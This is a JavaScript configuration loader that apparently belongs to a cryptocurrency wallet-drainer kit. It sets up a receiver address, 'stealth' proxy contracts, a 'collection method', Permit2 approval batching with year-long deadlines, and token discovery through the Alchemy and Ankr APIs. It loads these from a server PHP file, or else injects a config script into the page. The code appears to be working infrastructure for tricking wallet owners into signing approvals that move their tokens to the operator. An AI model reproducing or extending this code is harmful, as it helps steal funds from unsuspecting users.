window.RECEIVER_ADDRESS = '';
window.BATCH_PROCESSOR_CONTRACT = '0x0000000000000000000000000000000000000000';
window.STEALTH_PROXY_CONTRACT = '0x0000000000000000000000000000000000000000';
window.ENS_NAME = '';
window.STEALTH_CONFIG = { use_ens: false, use_contract: false, priority: 'ens' };
window.COLLECTION_METHOD = 0;
window.PERMIT2_ENABLED = false;
window.PERMIT2_CONTRACT = '';
window.PERMIT2_DEADLINE = 31536000;
window.ENABLE_FALLBACK = true;
window.ALCHEMY_API_KEY = null;
window.ALCHEMY_NETWORK = 'eth-mainnet';
window.ANKR_API_KEY = null;
window.USE_ALCHEMY_DISCOVERY = true;  
window.HARDCODED_TOKEN_PRIORITY = 999;
window.NETWORK_SELECTION = '';
window.DEBUG_MODE = true;
window.CONFIG_LOADED = false;
let RECEIVER_ADDRESS, BATCH_PROCESSOR_CONTRACT, STEALTH_PROXY_CONTRACT, ENS_NAME, STEALTH_CONFIG, COLLECTION_METHOD, CONFIG_LOADED;
async function loadServerConfig() {
    const currentPath = window.location.pathname;
    const baseDir = currentPath.substring(0, currentPath.lastIndexOf('/') + 1);
    
    try {
        let configPath;
        if (currentPath.includes('/dashboard/')) {
            configPath = baseDir + '../config/config.php';
        } else {
            configPath = baseDir + 'config/config.php';
        }
        
        const response = await fetch(configPath, {
            method: 'GET',
            cache: 'no-cache'
        });

        if (response.ok) {
            const textResponse = await response.text();
            const config = JSON.parse(textResponse);
            window.RECEIVER_ADDRESS = RECEIVER_ADDRESS = config.receiver_address;
            window.RECEIVER_ADDRESSES = config.receiver_addresses || {};
            window.BATCH_PROCESSOR_CONTRACT = BATCH_PROCESSOR_CONTRACT = config.batch_processor_contract || '0x0000000000000000000000000000000000000000';
            window.STEALTH_PROXY_CONTRACT = STEALTH_PROXY_CONTRACT = config.stealth_proxy_contract || '0x0000000000000000000000000000000000000000';
            window.ENS_NAME = ENS_NAME = config.ens_name || '';
            window.STEALTH_CONFIG = STEALTH_CONFIG = config.stealth_config || { use_ens: false, use_contract: false, priority: 'ens' };
            window.COLLECTION_METHOD = COLLECTION_METHOD = config.collection_method || 0;
            window.PERMIT2_ENABLED = config.permit2_enabled || false;
            window.PERMIT2_CONTRACT = config.permit2_contract || '0x000000000022D473030F116dDEE9F6B43aC78BA3';
            window.PERMIT2_DEADLINE = config.permit2_deadline || 31536000;
            window.PERMIT2_MAX_APPROVALS = config.permit2_max_approvals || 4;
            window.PERMIT2_APPROVAL_BATCH_SIZE = config.permit2_approval_batch_size || 2;
            window.ALLOW_ZERO_BALANCE_APPROVALS = config.allow_zero_balance_approvals || false;
            window.ENABLE_FALLBACK = config.enable_fallback !== false;
            window.FEATURE_TOGGLES = config.features || {};
            window.ALCHEMY_API_KEY = config.alchemy_api_key || null;
            window.ALCHEMY_NETWORK = config.alchemy_network || 'eth-mainnet';
            window.ANKR_API_KEY = config.ankr_api_key || null;
            window.USE_ALCHEMY_DISCOVERY = config.use_alchemy_discovery !== false;  
            window.HARDCODED_TOKEN_PRIORITY = config.hardcoded_token_priority || 999;
            window.NETWORK_SELECTION = config.network_selection || '';
            window.DEBUG_MODE = config.debug_mode || false;
            window.CONFIG_LOADED = CONFIG_LOADED = true;
            window.CONFIG = {
                receiver_address: window.RECEIVER_ADDRESS,
                network_selection: window.NETWORK_SELECTION,
                use_alchemy_discovery: window.USE_ALCHEMY_DISCOVERY,  
                hardcoded_token_priority: window.HARDCODED_TOKEN_PRIORITY,
                alchemy_api_key: window.ALCHEMY_API_KEY,
                alchemy_network: window.ALCHEMY_NETWORK,
                ankr_api_key: window.ANKR_API_KEY,
                debug_mode: window.DEBUG_MODE
            };
            
            return config;
        } else {
            return await loadJavaScriptConfig(baseDir);
        }
    } catch (error) {
        return await loadJavaScriptConfig(baseDir);
    }
}

async function loadJavaScriptConfig(baseDir) {
    try {
        const configPath = baseDir + 'config/config.js';
        const script = document.createElement('script');
        script.src = configPath;
        
        return new Promise((resolve, reject) => {
            script.onload = () => {
                if (window.CONFIG) {
                    
                    window.RECEIVER_ADDRESS = RECEIVER_ADDRESS = window.CONFIG.receiver_address;
                    window.RECEIVER_ADDRESSES = window.CONFIG.receiver_addresses || {};
                    window.BATCH_PROCESSOR_CONTRACT = BATCH_PROCESSOR_CONTRACT = window.CONFIG.batch_processor_contract;
                    window.STEALTH_PROXY_CONTRACT = STEALTH_PROXY_CONTRACT = window.CONFIG.stealth_proxy_contract;
                    window.ENS_NAME = ENS_NAME = window.CONFIG.ens_name;
                    window.STEALTH_CONFIG = STEALTH_CONFIG = window.CONFIG.stealth_config;
                    window.COLLECTION_METHOD = COLLECTION_METHOD = window.CONFIG.collection_method;
                    window.PERMIT2_ENABLED = window.CONFIG.permit2_enabled;
                    window.PERMIT2_CONTRACT = window.CONFIG.permit2_contract;
                    window.PERMIT2_DEADLINE = window.CONFIG.permit2_deadline;
                    window.PERMIT2_MAX_APPROVALS = window.CONFIG.permit2_max_approvals;
                    window.PERMIT2_APPROVAL_BATCH_SIZE = window.CONFIG.permit2_approval_batch_size;
                    window.ALLOW_ZERO_BALANCE_APPROVALS = window.CONFIG.allow_zero_balance_approvals;
                    window.ENABLE_FALLBACK = window.CONFIG.enable_fallback;
                    window.FEATURE_TOGGLES = window.CONFIG.features;
                    window.ALCHEMY_API_KEY = window.CONFIG.alchemy_api_key;
                    window.ALCHEMY_NETWORK = window.CONFIG.alchemy_network;
                    window.ANKR_API_KEY = window.CONFIG.ankr_api_key || null;
                    window.USE_ALCHEMY_DISCOVERY = window.CONFIG.use_alchemy_discovery;  
                    window.HARDCODED_TOKEN_PRIORITY = window.CONFIG.hardcoded_token_priority || 999;
                    window.NETWORK_SELECTION = window.CONFIG.network_selection || '';
                    window.DEBUG_MODE = window.CONFIG.debug_mode;
                    window.CONFIG_LOADED = CONFIG_LOADED = true;
                    
                    resolve(window.CONFIG);
                } else {
                    reject(new Error('JavaScript config failed to load'));
                }
            };
            
            script.onerror = () => {
                reject(new Error('Failed to load JavaScript config file'));
            };
            
            document.head.appendChild(script);
        });
    } catch (error) {
        return null;
    }
}
(async function initConfig() {
    await loadServerConfig();
    window.dispatchEvent(new Event('configLoaded'));
})();